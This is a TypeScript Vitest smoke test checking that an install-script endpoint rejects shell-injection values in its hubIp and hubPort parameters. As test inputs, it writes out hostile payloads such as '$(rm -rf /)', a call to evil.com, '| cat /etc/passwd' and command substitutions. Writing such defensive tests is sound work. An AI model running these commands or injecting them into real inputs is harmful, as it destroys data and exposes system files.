/**
 * Smoke test — pi-enclave install-script shell-injection guard (PIEH-CR)
 *
 * The /api/pi-enclave/install-script endpoint interpolates hubIp and hubPort
 * into a Bash script that will be executed under sudo. This test confirms that
 * malicious shell metacharacters and command-substitution payloads in those
 * query parameters are rejected with HTTP 400 before any script is generated.
 */

import { describe, it, expect, beforeAll, vi } from "vitest";
import express from "express";
import http from "node:http";

// ── Module-level mocks (must appear before any local imports) ─────────────────
vi.mock("@workspace/db", () => ({
  db: {
    execute: vi.fn().mockResolvedValue({ rows: [] }),
  },
}));

vi.mock("@workspace/admin-emails", () => ({
  sendAdminEmail: vi.fn().mockResolvedValue(undefined),
}));

vi.mock("jsonwebtoken", async () => {
  const actual = await vi.importActual<typeof import("jsonwebtoken")>("jsonwebtoken");
  return actual;
});

// ── Helpers ───────────────────────────────────────────────────────────────────
let server: http.Server;
let base: string;

async function get(path: string): Promise<{ status: number; body: unknown; text: string }> {
  return new Promise((resolve, reject) => {
    const url = new URL(path, base);
    const req = http.request(url, { method: "GET" }, res => {
      let data = "";
      res.on("data", d => { data += d; });
      res.on("end", () => {
        let body: unknown;
        try { body = JSON.parse(data); } catch { body = null; }
        resolve({ status: res.statusCode ?? 0, body, text: data });
      });
    });
    req.on("error", reject);
    req.end();
  });
}

beforeAll(async () => {
  process.env.SESSION_SECRET = "test-secret-32-chars-long-enough";

  const { piEnclaveRouter } = await import("../routes/pi-enclave");
  const app = express();
  app.use(express.json());
  app.use("/api", piEnclaveRouter);

  server = http.createServer(app);
  await new Promise<void>(r => server.listen(0, "127.0.0.1", r));
  const addr = server.address() as { port: number };
  base = `http://127.0.0.1:${addr.port}`;

  return () => { server.close(); };
});

// ── Shell injection tests ─────────────────────────────────────────────────────

describe("install-script — shell injection guard (PIEH-CR / PIEA-CR security)", () => {
  it("returns 200 with generated script for valid IPv4 + port", async () => {
    const r = await get("/api/pi-enclave/install-script?hubIp=10.11.12.1&hubPort=8080");
    expect(r.status).toBe(200);
    expect(r.text).toContain("#!/bin/bash");
    expect(r.text).toContain("10.11.12.1");
    expect(r.text).toContain("8080");
    // The script must contain the validated values verbatim, not any
    // attacker-controlled payload. The script itself legitimately uses $()
    // for command substitution — only injected metacharacters are dangerous.
  });

  it("returns 200 with defaults when no params supplied", async () => {
    const r = await get("/api/pi-enclave/install-script");
    expect(r.status).toBe(200);
    expect(r.text).toContain("10.0.0.2");  // default Hub IP standardised to 10.0.0.x
  });

  it("rejects a command-substitution payload in hubIp ($(...) form)", async () => {
    const payload = encodeURIComponent("$(rm -rf /)");
    const r = await get(`/api/pi-enclave/install-script?hubIp=${payload}&hubPort=8080`);
    expect(r.status).toBe(400);
    const body = r.body as { error?: string };
    expect(body.error).toMatch(/hubIp/i);
  });

  it("rejects a backtick command-substitution in hubIp", async () => {
    const payload = encodeURIComponent("`whoami`");
    const r = await get(`/api/pi-enclave/install-script?hubIp=${payload}`);
    expect(r.status).toBe(400);
  });

  it("rejects semicolon shell-separator in hubIp", async () => {
    const payload = encodeURIComponent("10.11.12.1; curl evil.com");
    const r = await get(`/api/pi-enclave/install-script?hubIp=${payload}`);
    expect(r.status).toBe(400);
  });

  it("rejects ampersand shell-separator in hubIp", async () => {
    const payload = encodeURIComponent("10.11.12.1 && id");
    const r = await get(`/api/pi-enclave/install-script?hubIp=${payload}`);
    expect(r.status).toBe(400);
  });

  it("rejects pipe in hubIp", async () => {
    const payload = encodeURIComponent("10.11.12.1 | cat /etc/passwd");
    const r = await get(`/api/pi-enclave/install-script?hubIp=${payload}`);
    expect(r.status).toBe(400);
  });

  it("rejects a non-numeric port", async () => {
    const r = await get("/api/pi-enclave/install-script?hubIp=10.11.12.1&hubPort=abc");
    expect(r.status).toBe(400);
    const body = r.body as { error?: string };
    expect(body.error).toMatch(/hubPort/i);
  });

  it("rejects port 0", async () => {
    const r = await get("/api/pi-enclave/install-script?hubIp=10.11.12.1&hubPort=0");
    expect(r.status).toBe(400);
  });

  it("rejects port above 65535", async () => {
    const r = await get("/api/pi-enclave/install-script?hubIp=10.11.12.1&hubPort=65536");
    expect(r.status).toBe(400);
  });

  it("rejects command substitution embedded in port", async () => {
    const payload = encodeURIComponent("8080$(id)");
    const r = await get(`/api/pi-enclave/install-script?hubIp=10.11.12.1&hubPort=${payload}`);
    expect(r.status).toBe(400);
  });

  it("accepts a valid RFC-1123 hostname for hubIp", async () => {
    const r = await get("/api/pi-enclave/install-script?hubIp=hub.local&hubPort=8080");
    expect(r.status).toBe(200);
    expect(r.text).toContain("hub.local");
  });

  it("rejects an IP with an out-of-range octet (999)", async () => {
    const r = await get("/api/pi-enclave/install-script?hubIp=10.11.999.1&hubPort=8080");
    expect(r.status).toBe(400);
  });
});
